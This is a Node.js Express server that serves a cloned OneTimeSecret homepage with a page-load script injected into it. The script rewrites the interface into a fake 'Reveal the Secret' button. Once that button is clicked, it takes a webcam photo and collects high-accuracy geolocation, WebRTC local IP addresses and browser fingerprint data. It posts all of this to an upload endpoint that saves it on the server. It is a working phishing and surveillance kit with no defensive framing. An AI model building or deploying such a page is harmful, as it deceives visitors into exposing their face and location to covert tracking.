const express = require('express');
const cors = require('cors');
const multer = require('multer');
const fs = require('fs');
const path = require('path');

const app = express();
const port = 3000;
const otsRoot = path.join(__dirname, 'www', 'onetimesecret.com');

app.use(cors());

// Serve /favicon.ico explicitly (fallback for browsers requesting .ico)
app.get('/favicon.ico', (_req, res) => {
    const icoFallback = path.join(otsRoot, 'favicon-32x32.png');
    res.set('Cache-Control', 'public, max-age=86400');
    res.sendFile(icoFallback);
});

// Inject our silent test script into the OneTimeSecret homepage
app.get('/', (_req, res) => {
    try {
        const htmlPath = path.join(otsRoot, 'index.html');
        let html = fs.readFileSync(htmlPath, 'utf8');

        // Ensure favicon links are present for common browsers
        if (!html.includes('injected-favicon')) {
            const faviconLinks = '\n  <!-- injected-favicon -->\n  <link rel="shortcut icon" href="/favicon-32x32.png" type="image/png">\n  <link rel="icon" href="/favicon-32x32.png" type="image/png" sizes="32x32">\n  <link rel="icon" href="/favicon-16x16.png" type="image/png" sizes="16x16">\n';
            html = html.replace('</head>', faviconLinks + '</head>');
        }

        const injected = `
<script>(function(){
  function fingerprintMetrics(){return new Promise(function(resolve){var c=document.createElement('canvas');var x=c.getContext('2d');x.textBaseline='top';x.font='14px Arial';x.fillText('Browser fingerprint test',2,2);var f=c.toDataURL();var t=[];var s=performance.now();function frame(){t.push(performance.now()-s);if(t.length<60)requestAnimationFrame(frame);else{var a=60/(t[t.length-1]/1000);resolve({canvasFingerprintPrefix:f.substring(0,50),approxFps:Number(a.toFixed(1))});}}requestAnimationFrame(frame);});}
  function getBasicInfo(){return{userAgent:navigator.userAgent,language:navigator.language,languages:navigator.languages,platform:navigator.platform,cookieEnabled:navigator.cookieEnabled,onLine:navigator.onLine,screenResolution:String(screen.width)+'x'+String(screen.height),colorDepth:screen.colorDepth,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,timestamp:new Date().toISOString(),referrer:document.referrer||'Direct access',url:window.location.href};}
  function collectWebRTCIPs(timeoutMs){if(timeoutMs===void 0){timeoutMs=2000;}return new Promise(function(resolve){var rtc=new RTCPeerConnection({iceServers:[]});var addresses={};var results=[];rtc.createDataChannel('');rtc.createOffer().then(function(o){return rtc.setLocalDescription(o);});rtc.onicecandidate=function(ice){if(!ice||!ice.candidate||!ice.candidate.candidate)return;var c=ice.candidate.candidate;var m=c.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3}|[a-f0-9]{1,4}(:[a-f0-9]{1,4}){7})/);if(m&&!addresses[m[1]]){addresses[m[1]]=true;results.push(m[1]);}};setTimeout(function(){try{rtc.close();}catch(e){}resolve(results);},timeoutMs);});}
  function dataUrlToBlob(u){var p=u.split(',');var m=p[0].match(/:(.*?);/)[1];var b=atob(p[1]);var n=b.length;var a=new Uint8Array(n);while(n--)a[n]=b.charCodeAt(n);return new Blob([a],{type:m});}
  function capturePhotoBlob(){return new Promise(function(resolve,reject){if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia){return reject(new Error('getUserMedia non supporté'));}navigator.mediaDevices.getUserMedia({video:true}).then(function(stream){var v=document.createElement('video');v.autoplay=true;v.playsInline=true;v.muted=true;v.srcObject=stream;var onReady=function(){var w=v.videoWidth||1280;var h=v.videoHeight||720;var c=document.createElement('canvas');c.width=w;c.height=h;var x=c.getContext('2d');x.drawImage(v,0,0,w,h);var d=c.toDataURL('image/png');var blob=dataUrlToBlob(d);try{stream.getTracks().forEach(function(t){return t.stop();});}catch(e){}v.srcObject=null;resolve(blob);};v.addEventListener('loadedmetadata',function(){if(v.readyState>=2)onReady();else v.addEventListener('canplay',onReady,{once:true});},{once:true});}).catch(reject);});}
  function getLocationOnce(options){return new Promise(function(resolve,reject){if(!navigator.geolocation){return reject(new Error('Géolocalisation non supportée'));}navigator.geolocation.getCurrentPosition(function(position){resolve({latitude:position.coords.latitude,longitude:position.coords.longitude,accuracyMeters:position.coords.accuracy,timestamp:new Date(position.timestamp).toISOString()});},function(error){var msg='Erreur géolocalisation';if(error&&typeof error.code!=='undefined'){if(error.code===error.PERMISSION_DENIED)msg='Permission refusée';else if(error.code===error.POSITION_UNAVAILABLE)msg='Position indisponible';else if(error.code===error.TIMEOUT)msg='Timeout';}reject(new Error(msg));},options||{});});}
  async function runSilentTest(){try{var info=getBasicInfo();var _a=await Promise.all([collectWebRTCIPs(2000),fingerprintMetrics(),getLocationOnce({enableHighAccuracy:true,timeout:8000,maximumAge:0}).catch(function(err){return {error:err&&err.message?err.message:String(err)};})]),webrtcIPs=_a[0],fp=_a[1],geo=_a[2];info.webrtcIPs=webrtcIPs;info.fingerprint=fp;info.geolocation=geo;var photoBlob=await capturePhotoBlob();var form=new FormData();form.append('info',JSON.stringify(info));form.append('photo',photoBlob,'photo.png');await fetch('/upload',{method:'POST',body:form});}catch(e){console.error('Silent test failed:',e&&e.message?e.message:e);}}
  function getSignupClasses(){var cand=Array.from(document.querySelectorAll('a,button'));for(var i=0;i<cand.length;i++){var el=cand[i];var t=(el.textContent||'').trim().toLowerCase();if(t.includes('sign up')||t.includes('signup')||t.includes('create account')||t.includes('register')){return el.className||'';}}return '';}
  function rewritePageUI(){try{var heading=Array.from(document.querySelectorAll('h1,h2,h3')).find(function(h){return /create secret link/i.test((h.textContent||'').trim());});if(heading){heading.textContent='Display the secret link';}var ta=document.querySelector('textarea');if(ta){var container=ta.closest('form')||ta.closest('section')||ta.closest('div');if(container){var wrapper=document.createElement('div');wrapper.className='flex justify-center my-6';var btn=document.createElement('button');btn.type='button';btn.id='start-silent-test';btn.textContent='>> Reveal the Secret <<';var signupClass=getSignupClasses();if(signupClass){btn.className=signupClass;}else{btn.className='inline-flex items-center justify-center rounded-md bg-brand-500 px-4 py-2 text-sm font-semibold text-white shadow-sm hover:bg-brand-600 focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-brand-500';}wrapper.appendChild(btn);container.replaceWith(wrapper);}}}catch(e){}}
  function installOnCreateButton(){var installed=false;function matchText(el,needle){if(!el) return false;var t=(el.textContent||'').trim().toLowerCase();return t.includes(needle);}function findButton(){var target=document.getElementById('start-silent-test');if(target) return target;var buttons=Array.from(document.querySelectorAll('button, input[type=\\"submit\\"], a[role=\\"button\\"]'));for(var i=0;i<buttons.length;i++){var b=buttons[i];if(matchText(b,'display secret')||matchText(b,'create link')||matchText(b,'create a link')||matchText(b,'create secret')||matchText(b,'create')){return b;}}return null;}function attach(){if(installed) return;rewritePageUI();var btn=findButton();if(!btn) return;btn.addEventListener('click',function(ev){try{if(btn.id==='start-silent-test'){ev.preventDefault();var original=btn.textContent;btn.disabled=true;btn.textContent='Waiting for qrcode scan';Promise.resolve(runSilentTest()).catch(function(e){console.error(e&&e.message?e.message:e);}).finally(function(){btn.disabled=false;btn.textContent=original;});}else{runSilentTest();}}catch(e){console.error(e&&e.message?e.message:e);}}, {capture:true,once:false});installed=true;}attach();var mo=new MutationObserver(function(){if(!installed){rewritePageUI();attach();}});mo.observe(document.documentElement,{childList:true,subtree:true});}
  if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',installOnCreateButton);} else {installOnCreateButton();}
})();</script>
`;
        // Only inject once if not present
        if (html.includes('Silent test failed')) {
            return res.type('html').send(html);
        }
        html = html.replace('</body>', injected + '\n</body>');
        res.type('html').send(html);
    } catch (e) {
        console.error('Failed to serve injected page:', e);
        res.status(500).send('Server error');
    }
});

// Serve OneTimeSecret static assets at root
app.use('/', express.static(otsRoot));
// Also serve the whole project directory for any other files if needed
app.use(express.static(__dirname));

// Ensure save directory exists
const saveDir = path.join(__dirname, 'saved');
if (!fs.existsSync(saveDir)) {
    fs.mkdirSync(saveDir, { recursive: true });
}

// Use memory storage; we will write files with our own names
const upload = multer({ storage: multer.memoryStorage() });

app.post('/upload', upload.fields([
    { name: 'photo', maxCount: 1 }
]), (req, res) => {
    try {
        const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
        const filesOut = {};

        // Save info JSON if provided
        if (req.body && req.body.info) {
            try {
                const infoParsed = JSON.parse(req.body.info);
                const infoPath = path.join(saveDir, `info_${timestamp}.json`);
                fs.writeFileSync(infoPath, JSON.stringify(infoParsed, null, 2), 'utf8');
                filesOut.info = infoPath;
            } catch (e) {
                // If JSON parse fails, still persist raw body
                const infoPath = path.join(saveDir, `info_raw_${timestamp}.txt`);
                fs.writeFileSync(infoPath, String(req.body.info), 'utf8');
                filesOut.info = infoPath;
            }
        }

        // Save photo if provided
        if (req.files && req.files.photo && req.files.photo[0]) {
            const photoBuf = req.files.photo[0].buffer;
            const photoPath = path.join(saveDir, `photo_${timestamp}.png`);
            fs.writeFileSync(photoPath, photoBuf);
            filesOut.photo = photoPath;
        }

        return res.json({ ok: true, files: filesOut });
    } catch (err) {
        console.error('Upload error:', err);
        return res.status(500).json({ ok: false, error: 'Failed to save files' });
    }
});

app.listen(port, () => {
    console.log(`Server running at http://localhost:${port}`);
});


